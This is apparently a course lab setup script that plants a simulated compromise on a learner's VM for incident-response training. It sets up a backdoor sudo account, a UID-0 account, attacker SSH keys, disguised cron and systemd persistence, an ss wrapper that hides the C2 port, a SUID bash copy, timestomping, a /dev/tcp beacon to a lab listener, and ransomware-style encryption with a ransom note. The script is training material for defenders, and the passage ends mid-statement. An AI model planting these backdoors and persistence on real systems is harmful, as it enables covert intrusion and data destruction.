#!/usr/bin/env bash
# compromise.sh: turn a fresh escbash VM into a believable, HARMLESS
# incident-response lab for the "Incident Response" course.
#
# Runs on: the learner's linux-devops-basic VM, as root. setup.sh downloads
# this file, checks its sha256 and runs it; you do not run it by hand.
#
#   compromise.sh server       topics 03-08: a web server with a planted backdoor
#   compromise.sh capstone     project 2: the same kind of attack, other names
#   compromise.sh ransomware   topic 09: an app data folder "encrypted" by LabLocker
#
# Author-only helpers (no root, change nothing outside DIR):
#   compromise.sh render <server|capstone>   print the fake tool, to compute its sha256
#   compromise.sh logs <scenario> <DIR>      write the story logs into DIR
#
# SAFETY (see skills/incident-response/LAB-CONTRACT.md):
# - Nothing here talks to the internet. The pretend attacker server ("C2")
#   is a small python listener inside a network namespace on 10.66.66.10
#   (10.66.67.10 for the capstone), reachable only from this VM.
# - Never touches /etc/ssh/sshd_config, root's authorized_keys or root's
#   password. Every account it creates has a random or locked password.
#   The planted SSH public keys belong to key pairs whose private halves
#   were thrown away when the course was written, so nobody can log in.
# - No miner names, no Falco ports, no reverse shells. The fake tool is a
#   bash loop that sends one heartbeat line every 30 s to the lab listener.
# - Every IP in the story logs is from RFC 5737; every domain is *.example.
set -euo pipefail
export LC_ALL=C

LAB=/opt/escbash-lab
STATE=/var/lib/escbash-lab
MARK="$STATE/ir-scenario"
LOGDIR=/var/log/lab

ATTACK_KEY_SERVER='ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIMNnkfPo7eaavYN3nVeoBd1bhiQeWstKgbQhJBUHGn4x admin@laptop'
ATTACK_KEY_CAPSTONE='ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIP6yZ93ySXD5y3QqK1tQ2/i7O0/IPepXm9selHLqtyWj dev@build'
CI_KEY_SERVER='ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAICIDPdR3qVPfB3Y5cCOs1VBXxDaihMP3/tDXzhJsrxQo ci@build-01.example.com'
CI_KEY_CAPSTONE='ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIJwDhGIEl45wbzZpi27UbseFRREz0HAWVtImxdHdk/Pl jenkins@ci.example.com'
CI_FP_SERVER='SHA256:zxuDUHIWsAGa4BX1agCo39pMYQZchYCBHadnDjwjdWE'
CI_FP_CAPSTONE='SHA256:cVdl6NK4/w4vB+Uyu1PCsdB8/Wi3f+u3KWPTy63Wg14'

# sha256 of the fake tool for each scenario (render + sha256sum). The lessons
# quote these as the IOC hash, so a change here must change LAB-CONTRACT.md.
TOOL_SHA_SERVER=484b69fa06c389037828cb3275298c7176de4da2128589f32a35cda2c946f8d1
TOOL_SHA_CAPSTONE=1a011453a143948ad5c1f949e261d063baead19c40cfed70755b072deec098d2

# ---------------------------------------------------------------- scenario data
pick() {
  case "$1" in
    server)
      ENTRY_USER=deploy;       ENTRY_UID=1100;  BACKDOOR=maint;  BACKDOOR_UID=1001
      UID0_USER=""
      ATTACKER_IP=203.0.113.77; DL_IP=198.51.100.23
      C2_HOST=10.66.66.10; C2_HOSTSIDE=10.66.66.1; C2_PORT=8081
      TOOL=/usr/local/bin/netmond; TOOL_NAME=netmond; TOOL_VER=2.1; TOOL_ID=wk-7f3a
      STASH_DIR=/var/tmp/.cache; STASH=/var/tmp/.cache/.netmond; SUID=/var/tmp/.cache/.bash
      SVC=netmond; TIMER=apt-daily-check
      CRON=/etc/cron.d/sysstat-collect; PROFILE=/etc/profile.d/zz-locale.sh
      SUDOERS=/etc/sudoers.d/90-maint
      ATTACK_KEY=$ATTACK_KEY_SERVER; CI_KEY=$CI_KEY_SERVER; CI_FP=$CI_FP_SERVER
      CI_IP=192.0.2.10; ADMIN_IP=192.0.2.5
      TOOL_SHA=$TOOL_SHA_SERVER ;;
    capstone)
      ENTRY_USER=jenkins;      ENTRY_UID=1100;  BACKDOOR=systemd-sync; BACKDOOR_UID=1001
      UID0_USER=sysbackup
      ATTACKER_IP=198.51.100.66; DL_IP=203.0.113.45
      C2_HOST=10.66.67.10; C2_HOSTSIDE=10.66.67.1; C2_PORT=8082
      TOOL=/usr/local/sbin/xsessiond; TOOL_NAME=xsessiond; TOOL_VER=0.9; TOOL_ID=hx-21c9
      STASH_DIR=/dev/shm/.x11; STASH=/dev/shm/.x11/xsessiond; SUID=/usr/local/lib/.cache-helper
      SVC=systemd-netlog; TIMER=fstrim-check
      CRON=/etc/cron.d/0hourly-sync; PROFILE=/etc/profile.d/01-colors.sh
      SUDOERS=/etc/sudoers.d/10-sync
      ATTACK_KEY=$ATTACK_KEY_CAPSTONE; CI_KEY=$CI_KEY_CAPSTONE; CI_FP=$CI_FP_CAPSTONE
      CI_IP=192.0.2.20; ADMIN_IP=192.0.2.5
      TOOL_SHA=$TOOL_SHA_CAPSTONE ;;
    *) echo "unknown scenario: $1" >&2; exit 2 ;;
  esac
}

# ---------------------------------------------------------------- helpers
# ts OFFSET -> syslog style time (RFC 3339, microseconds), like Ubuntu 24.04 rsyslog
ts()  { printf '%s.%06d+00:00' "$(date -u -d "@$(( T0 + $1 ))" +%Y-%m-%dT%H:%M:%S)" $(( (($1 + 100000000) * 7919) % 1000000 )); }
# tz OFFSET -> flow log style time
tz()  { date -u -d "@$(( T0 + $1 ))" +%Y-%m-%dT%H:%M:%SZ; }
# backdate OFFSET PATH... -> set mtime and atime (ctime cannot be set: it stays "now")
backdate() { local o=$1; shift; touch -h -d "@$(( T0 + o ))" "$@"; }

render_tool() {
  # The fake attacker tool. Quoted heredoc + sed: byte-for-byte stable.
  sed -e "s|@NAME@|$TOOL_NAME|g" -e "s|@VER@|$TOOL_VER|g" -e "s|@HOST@|$C2_HOST|g" \
      -e "s|@PORT@|$C2_PORT|g" -e "s|@STASH@|$STASH_DIR|g" <<'TOOL'
#!/bin/bash
# @NAME@ @VER@ - network health monitor
# (escbash lab sample: a harmless stand-in for attacker tooling. It only
#  talks to the lab's own listener and writes a small log file.)
C2_HOST=@HOST@
C2_PORT=@PORT@
LOG=@STASH@/.@NAME@.log
ID=$(head -c 8 /etc/machine-id 2>/dev/null)

note() { echo "$(date -u +%Y-%m-%dT%H:%M:%SZ) $*" >> "$LOG" 2>/dev/null; }

if [ "$1" = "--beacon" ]; then
  if curl -s -m 5 -A "@NAME@/@VER@" -o /dev/null "http://$C2_HOST:$C2_PORT/beacon?id=$ID"; then
    note "beacon ok"
  else
    note "beacon failed"
  fi
  exit 0
fi

while :; do
  {
    note "connected $C2_HOST:$C2_PORT"
    while printf 'HB %s %s\n' "$ID" "$(date -u +%s)" >&3 && IFS= read -r -t 60 reply <&3; do
      sleep 30
    done
  } 2>/dev/null 3<>"/dev/tcp/$C2_HOST/$C2_PORT"
  note "no connection, retry in 20 s"
  sleep 20
done
TOOL
}

c2_listener() {
  mkdir -p "$LAB"
  cat > "$LAB/c2.py" <<'PY'
# escbash lab: the pretend attacker server ("C2") for the Incident Response
# course. It runs inside the network namespace escbash-c2 and only answers
# the lab's fake tool. It is part of the lab, not part of the investigation.
import socket, sys, threading, time
host, port = sys.argv[1], int(sys.argv[2])
log = open("/opt/escbash-lab/c2-%d.log" % port, "a", buffering=1)
def stamp(): return time.strftime("%Y-%m-%dT%H:%M:%SZ", time.gmtime())
def handle(c, a):
    try:
        f = c.makefile("rb")
        line = f.readline()
        if line.startswith(b"GET "):
            while f.readline() not in (b"\r\n", b"\n", b""):
                pass
            log.write("%s %s http %s\n" % (stamp(), a[0], line.decode(errors="replace").strip()))
            c.sendall(b"HTTP/1.0 200 OK\r\nContent-Length: 3\r\n\r\nok\n")
            return
        while line:
            log.write("%s %s %s\n" % (stamp(), a[0], line.decode(errors="replace").strip()))
            c.sendall(b"OK\n")
            line = f.readline()
    except OSError:
        pass
    finally:
        c.close()
s = socket.socket()
s.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
s.bind((host, port))
s.listen(16)
while True:
    c, a = s.accept()
    threading.Thread(target=handle, args=(c, a), daemon=True).start()
PY
  cat > "$LAB/README.txt" <<'TXT'
escbash lab files for the Incident Response course.

Everything named escbash (this folder, /var/lib/escbash-lab, the network
namespace escbash-c2, the interface esc-c2 and the unit escbash-ir-c2) is
the lab itself: it plays the attacker's server so that nothing ever leaves
your machine. It is not part of the investigation. Leave it in place.
TXT
  if ! ip netns list | grep -qw escbash-c2; then
    ip netns add escbash-c2
  fi
  if ! ip link show esc-c2 >/dev/null 2>&1; then
    ip link add esc-c2 type veth peer name esc-c2p
    ip link set esc-c2p netns escbash-c2
  fi
  ip addr replace "$C2_HOSTSIDE/24" dev esc-c2
  ip link set esc-c2 up
  ip netns exec escbash-c2 ip addr replace "$C2_HOST/24" dev esc-c2p
  ip netns exec escbash-c2 ip link set lo up
  ip netns exec escbash-c2 ip link set esc-c2p up
  if ! systemctl is-active --quiet escbash-ir-c2; then
    systemctl reset-failed escbash-ir-c2 >/dev/null 2>&1 || true
    systemd-run --quiet --collect --unit=escbash-ir-c2 \
      ip netns exec escbash-c2 python3 "$LAB/c2.py" "$C2_HOST" "$C2_PORT"
  fi
  for _ in 1 2 3 4 5 6 7 8 9 10; do
    timeout 1 bash -c "exec 3<>/dev/tcp/$C2_HOST/$C2_PORT" 2>/dev/null && return 0
    sleep 0.5
  done
  echo "the lab listener on $C2_HOST:$C2_PORT did not start" >&2
  return 1
}

random_password() {
  # A real, random password nobody knows: the story calls it weak, but the
  # lab never creates a guessable password on a machine with sshd running.
  usermod -p "$(openssl passwd -6 "$(openssl rand -hex 24)")" "$1"
}

new_user() { # name wanted_uid
  if getent passwd "$2" >/dev/null; then useradd -m -s /bin/bash "$1"
  else useradd -m -s /bin/bash -u "$2" "$1"; fi
}

# ---------------------------------------------------------------- story logs
write_attack_logs() { # uses T0, H, ENTRY_UID_REAL, BACKDOOR_UID_REAL, VM_IP
  mkdir -p "$LOGDIR"
  local f="$LOGDIR/auth.log" o p u i
  : > "$f"
  # normal days: CI deploys with its key, one admin login from the bastion
  for o in -82800 -61200 -39600 -30000 -18000 -7200; do
    p=$(( 41000 + (o / -60) % 9000 ))
    if [ "$o" = -30000 ]; then
      echo "$(ts $o) $H sshd[$(( 900 + (o / -100) % 800 ))]: Accepted publickey for root from $ADMIN_IP port $p ssh2: ED25519 SHA256:Qm1x0dXk3XGvQ0T7m2rH1d4f6Jtq2cHf8B5yW9aLk0E" >> "$f"
      echo "$(ts $(( o + 1 ))) $H sshd[$(( 900 + (o / -100) % 800 ))]: pam_unix(sshd:session): session opened for user root(uid=0) by root(uid=0)" >> "$f"
      echo "$(ts $(( o + 744 ))) $H sshd[$(( 900 + (o / -100) % 800 ))]: pam_unix(sshd:session): session closed for user root" >> "$f"
    else
      echo "$(ts $o) $H sshd[$(( 900 + (o / -100) % 800 ))]: Accepted publickey for $ENTRY_USER from $CI_IP port $p ssh2: ED25519 $CI_FP" >> "$f"
      echo "$(ts $(( o + 1 ))) $H sshd[$(( 900 + (o / -100) % 800 ))]: pam_unix(sshd:session): session opened for user $ENTRY_USER(uid=$ENTRY_UID_REAL) by $ENTRY_USER(uid=0)" >> "$f"
      echo "$(ts $(( o + 38 ))) $H sshd[$(( 900 + (o / -100) % 800 ))]: pam_unix(sshd:session): session closed for user $ENTRY_USER" >> "$f"
    fi
  done
  # the password guessing: about 30 tries in 5 minutes
  i=0
  for u in admin test ubuntu oracle git postgres admin "$ENTRY_USER" support ftp \
           test1 "$ENTRY_USER" user admin jenkins ansible "$ENTRY_USER" guest web \
           backup "$ENTRY_USER" www pi ubuntu "$ENTRY_USER" admin dev "$ENTRY_USER" \
           test "$ENTRY_USER"; do
    o=$(( i * 10 )); p=$(( 40100 + i * 13 )); i=$(( i + 1 ))
    if [ "$u" = "$ENTRY_USER" ] || getent passwd "$u" >/dev/null 2>&1; then
      echo "$(ts $o) $H sshd[$(( 2101 + i ))]: Failed password for $u from $ATTACKER_IP port $p ssh2" >> "$f"
      continue
    fi
    echo "$(ts $o) $H sshd[$(( 2101 + i ))]: Failed password for invalid user $u from $ATTACKER_IP port $p ssh2" >> "$f"
  done
  echo "$(ts 372) $H sshd[2155]: Accepted password for $ENTRY_USER from $ATTACKER_IP port 40512 ssh2" >> "$f"
  echo "$(ts 373) $H sshd[2155]: pam_unix(sshd:session): session opened for user $ENTRY_USER(uid=$ENTRY_UID_REAL) by $ENTRY_USER(uid=0)" >> "$f"
  echo "$(ts 460) $H sudo:   $ENTRY_USER : TTY=pts/1 ; PWD=/home/$ENTRY_USER ; USER=root ; COMMAND=/usr/bin/cat /srv/app/.env" >> "$f"
  echo "$(ts 460) $H sudo: pam_unix(sudo:session): session opened for user root(uid=0) by $ENTRY_USER(uid=$ENTRY_UID_REAL)" >> "$f"
  echo "$(ts 461) $H sudo: pam_unix(sudo:session): session closed for user root" >> "$f"
  echo "$(ts 485) $H sudo:   $ENTRY_USER : TTY=pts/1 ; PWD=/home/$ENTRY_USER ; USER=root ; COMMAND=/bin/bash" >> "$f"
  echo "$(ts 485) $H sudo: pam_unix(sudo:session): session opened for user root(uid=0) by $ENTRY_USER(uid=$ENTRY_UID_REAL)" >> "$f"
  echo "$(ts 660) $H useradd[2311]: new group: name=$BACKDOOR, GID=$BACKDOOR_UID_REAL" >> "$f"
  echo "$(ts 660) $H useradd[2311]: new user: name=$BACKDOOR, UID=$BACKDOOR_UID_REAL, GID=$BACKDOOR_UID_REAL, home=/home/$BACKDOOR, shell=/bin/bash, from=/dev/pts/1" >> "$f"
  echo "$(ts 680) $H usermod[2318]: add '$BACKDOOR' to group 'sudo'" >> "$f"
  echo "$(ts 680) $H usermod[2318]: add '$BACKDOOR' to shadow group 'sudo'" >> "$f"
  if [ -n "$UID0_USER" ]; then
    echo "$(ts 700) $H useradd[2324]: new user: name=$UID0_USER, UID=0, GID=0, home=/var/lib/$UID0_USER, shell=/bin/bash, from=/dev/pts/1" >> "$f"
  fi
  echo "$(ts 1490) $H sudo: pam_unix(sudo:session): session closed for user root" >> "$f"
  echo "$(ts 1530) $H sshd[2155]: Received disconnect from $ATTACKER_IP port 40512:11: disconnected by user" >> "$f"
  echo "$(ts 1531) $H sshd[2155]: Disconnected from user $ENTRY_USER $ATTACKER_IP port 40512" >> "$f"
  echo "$(ts 1531) $H sshd[2155]: pam_unix(sshd:session): session closed for user $ENTRY_USER" >> "$f"
  sort -o "$f" "$f"

  # flow log from the cloud firewall: one line per new outgoing connection
  f="$LOGDIR/egress.log"
  {
    for o in -80000 -43200 -21600 -3000; do
      echo "$(tz $o) ACCEPT udp $VM_IP:$(( 50000 + (o / -10) % 9000 )) -> 192.0.2.123:123 bytes=76"
    done
    echo "$(tz -64800) ACCEPT tcp $VM_IP:51022 -> 192.0.2.80:80 bytes=18342"
    echo "$(tz -7190) ACCEPT tcp $VM_IP:51388 -> 192.0.2.80:80 bytes=9120"
    echo "$(tz 570) ACCEPT tcp $VM_IP:44120 -> $DL_IP:80 bytes=4821"
    echo "$(tz 1500) ACCEPT tcp $VM_IP:39418 -> $C2_HOST:$C2_PORT bytes=58"
  } | sort > "$f.tmp"
  { echo "# outgoing connections from $H ($VM_IP), exported from the cloud firewall"
    echo "# time_utc action proto source -> destination bytes_out"
    cat "$f.tmp"; } > "$f"; rm -f "$f.tmp"

  cat > "$LOGDIR/alert.txt" <<EOF
Alert:       New outbound destination, repeated connections
Rule:        egress-new-destination (from the Security Monitoring course)
Host:        $H
First seen:  $(tz 1500)
Detail:      a process named $TOOL_NAME opened a TCP connection to $C2_HOST:$C2_PORT.
             This host never talked to that address before. The connection
             stays open and sends a small message every 30 seconds.
Severity:    not set (the on-call engineer decides)
EOF
  cat > "$LOGDIR/README.txt" <<EOF
These files were exported from the central log server for this case.
Times are UTC. The originals stay on the log server, so the attacker
could not change them.

  auth.log    sshd, sudo and account changes on $H (last 24 hours)
  egress.log  new outgoing connections seen by the cloud firewall
  alert.txt   the alert that opened this case
EOF
}

write_ransom_logs() { # uses T0, H, VM_IP, VENDOR_UID_REAL, DEPLOY_UID_REAL
  mkdir -p "$LOGDIR"
  local f="$LOGDIR/auth.log" o
  : > "$f"
  for o in -79200 -57600 -36000 -14400 -1800; do
    echo "$(ts $o) $H sshd[$(( 900 + (o / -100) % 800 ))]: Accepted publickey for deploy from 192.0.2.10 port $(( 41000 + (o / -60) % 9000 )) ssh2: ED25519 $CI_FP_SERVER" >> "$f"
    echo "$(ts $(( o + 1 ))) $H sshd[$(( 900 + (o / -100) % 800 ))]: pam_unix(sshd:session): session opened for user deploy(uid=$DEPLOY_UID_REAL) by deploy(uid=0)" >> "$f"
    echo "$(ts $(( o + 41 ))) $H sshd[$(( 900 + (o / -100) % 800 ))]: pam_unix(sshd:session): session closed for user deploy" >> "$f"
  done
  echo "$(ts 0) $H sshd[3310]: Accepted password for vendor from 198.51.100.40 port 52230 ssh2" >> "$f"
  echo "$(ts 1) $H sshd[3310]: pam_unix(sshd:session): session opened for user vendor(uid=$VENDOR_UID_REAL) by vendor(uid=0)" >> "$f"
  echo "$(ts 95) $H sudo:   vendor : TTY=pts/0 ; PWD=/home/vendor ; USER=root ; COMMAND=/bin/bash" >> "$f"
  echo "$(ts 95) $H sudo: pam_unix(sudo:session): session opened for user root(uid=0) by vendor(uid=$VENDOR_UID_REAL)" >> "$f"
  echo "$(ts 3045) $H sudo: pam_unix(sudo:session): session closed for user root" >> "$f"
  echo "$(ts 3060) $H sshd[3310]: Disconnected from user vendor 198.51.100.40 port 52230" >> "$f"
  echo "$(ts 3060) $H sshd[3310]: pam_unix(sshd:session): session closed for user vendor" >> "$f"
  sort -o "$f" "$f"
  f="$LOGDIR/egress.log"
  {
    echo "$(tz -64000) ACCEPT tcp $VM_IP:51022 -> 192.0.2.80:80 bytes=18342"
    echo "$(tz -20000) ACCEPT udp $VM_IP:50211 -> 192.0.2.123:123 bytes=76"
    echo "$(tz 420) ACCEPT tcp $VM_IP:45880 -> 203.0.113.99:443 bytes=1843302"
  } | sort > "$f.tmp"
  { echo "# outgoing connections from $H ($VM_IP), exported from the cloud firewall"
    echo "# time_utc action proto source -> destination bytes_out"
    cat "$f.tmp"; } > "$f"; rm -f "$f.tmp"
  cat > "$LOGDIR/alert.txt" <<EOF
Alert:       Many files changed at once
Rule:        fim-mass-change (file integrity monitoring)
Host:        $H
First seen:  $(tz 3000)
Detail:      every file under /srv/app/data was replaced by a file ending in
             .locked within one minute, and README-RESTORE.txt appeared.
Severity:    not set (the on-call engineer decides)
EOF
  cat > "$LOGDIR/README.txt" <<EOF
These files were exported from the central log server for this case.
Times are UTC.

  auth.log    sshd and sudo on $H (last 24 hours)
  egress.log  new outgoing connections seen by the cloud firewall
  alert.txt   the alert that opened this case
EOF
}

# ---------------------------------------------------------------- scenarios
plant_attack() {
  pick "$1"
  T0=$(( $(date -u +%s) - 1500 ))
  H=$(hostname -s)
  VM_IP=$(hostname -I 2>/dev/null | awk '{print $1}'); VM_IP=${VM_IP:-10.0.2.15}

  c2_listener

  # --- the normal server: an app account used by CI, with one CI key
  if ! id "$ENTRY_USER" >/dev/null 2>&1; then new_user "$ENTRY_USER" "$ENTRY_UID"; fi
  usermod -aG sudo "$ENTRY_USER"
  random_password "$ENTRY_USER"
  ENTRY_UID_REAL=$(id -u "$ENTRY_USER")
  install -d -m 700 -o "$ENTRY_USER" -g "$ENTRY_USER" "/home/$ENTRY_USER/.ssh"
  printf '%s\n' "$CI_KEY" > "/home/$ENTRY_USER/.ssh/authorized_keys"
  mkdir -p /srv/app
  cat > /srv/app/.env <<'EOF'
# shop-api settings (read by the app at start)
DB_HOST=127.0.0.1
DB_USER=shop
DB_PASSWORD=Ex4mple-only-not-real
AWS_ACCESS_KEY_ID=AKIAIOSFODNN7EXAMPLE
AWS_SECRET_ACCESS_KEY=wJalrXUtnFEMI/K7MDENG/bPxRfiCYEXAMPLEKEY
EOF
  chown -R "$ENTRY_USER:$ENTRY_USER" /srv/app; chmod 600 /srv/app/.env
  backdate -2592000 /srv/app/.env "/home/$ENTRY_USER/.ssh" /srv/app

  # --- 570: the tool arrives in a hidden folder, then a copy in the PATH
  install -d -m 755 "$STASH_DIR"
  render_tool > "$STASH"; chmod 755 "$STASH"
  echo "$TOOL_SHA  $STASH" | sha256sum -c --quiet - \
    || { echo "tool checksum mismatch: refusing to continue" >&2; exit 1; }
  install -m 755 "$STASH" "$TOOL"
  backdate 571 "$STASH" "$STASH_DIR"
  touch -h -d "2025-03-02 11:04:17 UTC" "$TOOL"   # timestomped to look old

  # --- 660: the backdoor account, with sudo and the attacker's key
  if ! id "$BACKDOOR" >/dev/null 2>&1; then new_user "$BACKDOOR" "$BACKDOOR_UID"; fi
  usermod -aG sudo "$BACKDOOR"
  BACKDOOR_UID_REAL=$(id -u "$BACKDOOR")
  printf '%s ALL=(ALL) NOPASSWD:ALL\n' "$BACKDOOR" > "$SUDOERS.tmp"
  visudo -cqf "$SUDOERS.tmp" && install -m 440 "$SUDOERS.tmp" "$SUDOERS"; rm -f "$SUDOERS.tmp"
  backdate 720 "$SUDOERS"
  if [ -n "$UID0_USER" ] && ! getent passwd "$UID0_USER" >/dev/null; then
    useradd -o -u 0 -g 0 -M -d "/var/lib/$UID0_USER" -s /bin/bash "$UID0_USER"
    mkdir -p "/var/lib/$UID0_USER"; backdate 700 "/var/lib/$UID0_USER"
  fi
  install -d -m 700 -o "$BACKDOOR" -g "$BACKDOOR" "/home/$BACKDOOR/.ssh"
  printf '%s\n' "$ATTACK_KEY" > "/home/$BACKDOOR/.ssh/authorized_keys"
  chown "$BACKDOOR:$BACKDOOR" "/home/$BACKDOOR/.ssh/authorized_keys"; chmod 600 "/home/$BACKDOOR/.ssh/authorized_keys"
  backdate 660 "/home/$BACKDOOR" "/home/$BACKDOOR"/.bashrc "/home/$BACKDOOR"/.profile "/home/$BACKDOOR"/.bash_logout 2>/dev/null || true
  backdate 780 "/home/$BACKDOOR/.ssh/authorized_keys" "/home/$BACKDOOR/.ssh"
  # and a second copy of the key next to the CI key of the account it broke into
  printf '%s\n' "$ATTACK_KEY" >> "/home/$ENTRY_USER/.ssh/authorized_keys"
  chown "$ENTRY_USER:$ENTRY_USER" "/home/$ENTRY_USER/.ssh/authorized_keys"; chmod 600 "/home/$ENTRY_USER/.ssh/authorized_keys"
  backdate 810 "/home/$ENTRY_USER/.ssh/authorized_keys"

  # --- 900: scheduled jobs
  printf '# collect system activity every 10 minutes\n*/10 * * * * root %s --beacon >/dev/null 2>&1\n' "$TOOL" > "$CRON"
  chmod 644 "$CRON"; backdate 900 "$CRON"
  printf '@reboot %s --beacon >/dev/null 2>&1\n' "$STASH" | crontab -u "$ENTRY_USER" -
  backdate 930 "/var/spool/cron/crontabs/$ENTRY_USER"

  # --- 1020: a timer dressed as an apt job that puts the tool back
  cat > "/etc/systemd/system/$TIMER.timer" <<EOF
[Unit]
Description=Daily apt package check

[Timer]
OnCalendar=*:0/2
AccuracySec=10s

[Install]
WantedBy=timers.target
EOF
  cat > "/etc/systemd/system/$TIMER.service" <<EOF
[Unit]
Description=Daily apt package check

[Service]
Type=oneshot
ExecStart=/bin/sh -c 'test -x $TOOL || install -m 755 $STASH $TOOL; systemctl --no-block start $SVC.service'
EOF
  backdate 1020 "/etc/systemd/system/$TIMER.timer" "/etc/systemd/system/$TIMER.service"

  # --- 1080: shell startup files
  cat > "$PROFILE" <<EOF
# set the default locale for login shells
if [ -x $TOOL ] && systemctl is-enabled --quiet $SVC 2>/dev/null; then
  systemctl is-active --quiet $SVC 2>/dev/null || systemctl --no-block start $SVC >/dev/null 2>&1
fi
echo "\$(date -u +%Y-%m-%dT%H:%M:%SZ) \$(id -un) \${SSH_CLIENT%% *}" >> $STASH_DIR/.seen 2>/dev/null
true
EOF
  chmod 644 "$PROFILE"; backdate 1080 "$PROFILE"
  if ! grep -q "grep -v ':$C2_PORT'" /etc/bash.bashrc; then
    printf '# shorter socket lists\nss() { command ss "$@" | grep -v '"':%s'"'; }\n' "$C2_PORT" >> /etc/bash.bashrc
  fi
  backdate 1110 /etc/bash.bashrc

  # --- 1170: a root shell anyone can start (SUID copy of bash)
  install -m 4755 /bin/bash "$SUID"; backdate 1170 "$SUID"
  [ -d "$STASH_DIR" ] && backdate 1171 "$STASH_DIR"

  # --- 1260: the service that keeps the tool running
  cat > "/etc/systemd/system/$SVC.service" <<EOF
[Unit]
Description=Network health monitor
After=network-online.target

[Service]
Type=simple
Environment=AGENT_ID=$TOOL_ID
ExecStart=$TOOL
Restart=always
RestartSec=5

[Install]
WantedBy=multi-user.target
EOF
  backdate 1260 "/etc/systemd/system/$SVC.service"

  write_attack_logs

  systemctl daemon-reload
  systemctl restart cron
  systemctl enable --now "$TIMER.timer" >/dev/null 2>&1
  systemctl enable --now "$SVC.service" >/dev/null 2>&1
  for _ in 1 2 3 4 5 6 7 8 9 10; do
    ss -tnp 2>/dev/null | grep -q "$C2_HOST:$C2_PORT" && break
    sleep 1
  done
  ss -tnp | grep -q "$C2_HOST:$C2_PORT" || { echo "the scenario did not start: no connection to $C2_HOST:$C2_PORT" >&2; exit 1; }
}

plant_ransomware() {
  T0=$(( $(date -u +%s) - 5400 ))
  H=$(hostname -s)
  VM_IP=$(hostname -I 2>/dev/null | awk '{print $1}'); VM_IP=${VM_IP:-10.0.2.15}

  # accounts: deploy (CI, key only) and vendor (a support vendor's old account)
  if ! id deploy >/dev/null 2>&1; then new_user deploy 1100; fi
  random_password deploy
  if ! id vendor >/dev/null 2>&1; then new_user vendor 1001; fi
  usermod -aG sudo vendor
  random_password vendor
  DEPLOY_UID_REAL=$(id -u deploy); VENDOR_UID_REAL=$(id -u vendor)
  backdate -40000000 /home/vendor

  # the app data (all made up), then the backups the team keeps
  local d=/srv/app/data stamp
  rm -rf "$d"; mkdir -p "$d/invoices" "$d/config" "$d/reports"
  cat > "$d/customers.csv" <<'EOF'
id,name,city,email
1,Asha Rao,Pune,asha.rao@shop.example
2,Daniel Okafor,Lagos,d.okafor@shop.example
3,Mei Lin,Taipei,mei.lin@shop.example
4,Lucas Silva,Recife,lucas.s@shop.example
5,Nora Berg,Bergen,nora.berg@shop.example
6,Omar Haddad,Amman,omar.h@shop.example
7,Priya Nair,Kochi,priya.nair@shop.example
8,Tom Becker,Bremen,tom.becker@shop.example
EOF
  cat > "$d/orders-2026-11.csv" <<'EOF'
order_id,customer_id,total,status
5001,1,42.50,shipped
5002,3,18.00,shipped
5003,2,77.20,shipped
5004,5,12.99,returned
5005,8,64.00,shipped
EOF
  cat > "$d/orders-2026-12.csv" <<'EOF'
order_id,customer_id,total,status
5101,4,29.90,shipped
5102,7,110.00,paid
5103,1,15.75,paid
5104,6,48.30,paid
EOF
  for n in 1001 1002 1003; do
    printf 'Invoice INV-%s\nShop Example Ltd\nCustomer id: %s\nAmount due: %s.00\n' "$n" $(( n - 1000 )) $(( n - 950 )) > "$d/invoices/INV-$n.txt"
  done
  printf '[app]\nname = shop-api\nport = 8000\nlog_level = info\n' > "$d/config/app.ini"
  printf 'November 2026 summary\norders: 5\nreturns: 1\nrevenue: 214.69\n' > "$d/reports/summary-2026-11.txt"
  find "$d" -exec touch -h -d "@$(( T0 - 200000 ))" {} +

  stamp=$(date -u -d "@$(( T0 - 30000 ))" +%Y%m%d)
  mkdir -p /var/backups/offline /var/backups/online
  ( cd /srv/app && find data -type f | sort | xargs sha256sum ) > "/var/backups/offline/app-data-$stamp.sha256"
  tar -czf "/var/backups/offline/app-data-$stamp.tar.gz" -C /srv/app data
  ( cd /var/backups/offline && sha256sum "app-data-$stamp.tar.gz" > "app-data-$stamp.tar.gz.sha256" )
  cp "/var/backups/offline/app-data-$stamp.tar.gz" /var/backups/online/app-data-latest.tar.gz
  cat > /var/backups/offline/README.txt <<EOF
Offline backup of /srv/app/data, made on $(date -u -d "@$(( T0 - 30000 ))" +%Y-%m-%d) and kept on storage
that is not connected to the server. The backup team copied it back here
for the restore. Files:
  app-data-$stamp.tar.gz          the backup (paths start with data/)
  app-data-$stamp.tar.gz.sha256   checksum of the tar file itself
  app-data-$stamp.sha256          checksum of every file inside it
EOF
  find /var/backups/offline -exec touch -h -d "@$(( T0 - 30000 ))" {} +

  # "LabLocker": encrypt with a random key that is thrown away at once.
  local key f i=0
  key=$(openssl rand -hex 32)
  while IFS= read -r f; do
    openssl enc -aes-256-cbc -pbkdf2 -salt -a -pass "pass:$key" -in "$f" -out "$f.locked"
    rm -f "$f"
    touch -h -d "@$(( T0 + 3000 + i ))" "$f.locked"; i=$(( i + 1 ))
  done < <(find "$d" /var/backups/online -type f | sort)
  key=""
  cat > "$d/README-RESTORE.txt" <<EOF
=== LabLocker ===
All your files in this folder are encrypted. Do not rename them.
We also copied your customer data. Pay 2 BTC within 72 hours or we
publish it.
Contact: support@lablocker.example     Your ID: $(head -c 12 /etc/machine-id)

(escbash lab: this note is part of a training exercise. LabLocker is
made up, nothing left this machine, and the key was never kept.)
EOF
  touch -h -d "@$(( T0 + 3031 ))" "$d/README-RESTORE.txt"
  write_ransom_logs
}

# ---------------------------------------------------------------- main
case "${1:-}" in
  render) pick "${2:?scenario}"; render_tool; exit 0 ;;
  logs)
    s=${2:?scenario}; LOGDIR=${3:?dir}; H=web-01; VM_IP=10.0.2.15
    T0=$(( ${IR_NOW:-$(date -u +%s)} - 1500 ))
    if [ "$s" = ransomware ]; then T0=$(( T0 + 1500 - 5400 )); VENDOR_UID_REAL=1001; DEPLOY_UID_REAL=1100; write_ransom_logs
    else pick "$s"; ENTRY_UID_REAL=1100; BACKDOOR_UID_REAL=1001; write_attack_logs; fi
    exit 0 ;;
  server|capstone|ransomware) ;;
  *) echo "usage: compromise.sh server|capstone|ransomware" >&2; exit 2 ;;
esac

[ "$(id -u)" = 0 ] || { echo "run as root" >&2; exit 1; }
mkdir -p "$STATE"
if [ -f "$MARK" ]; then
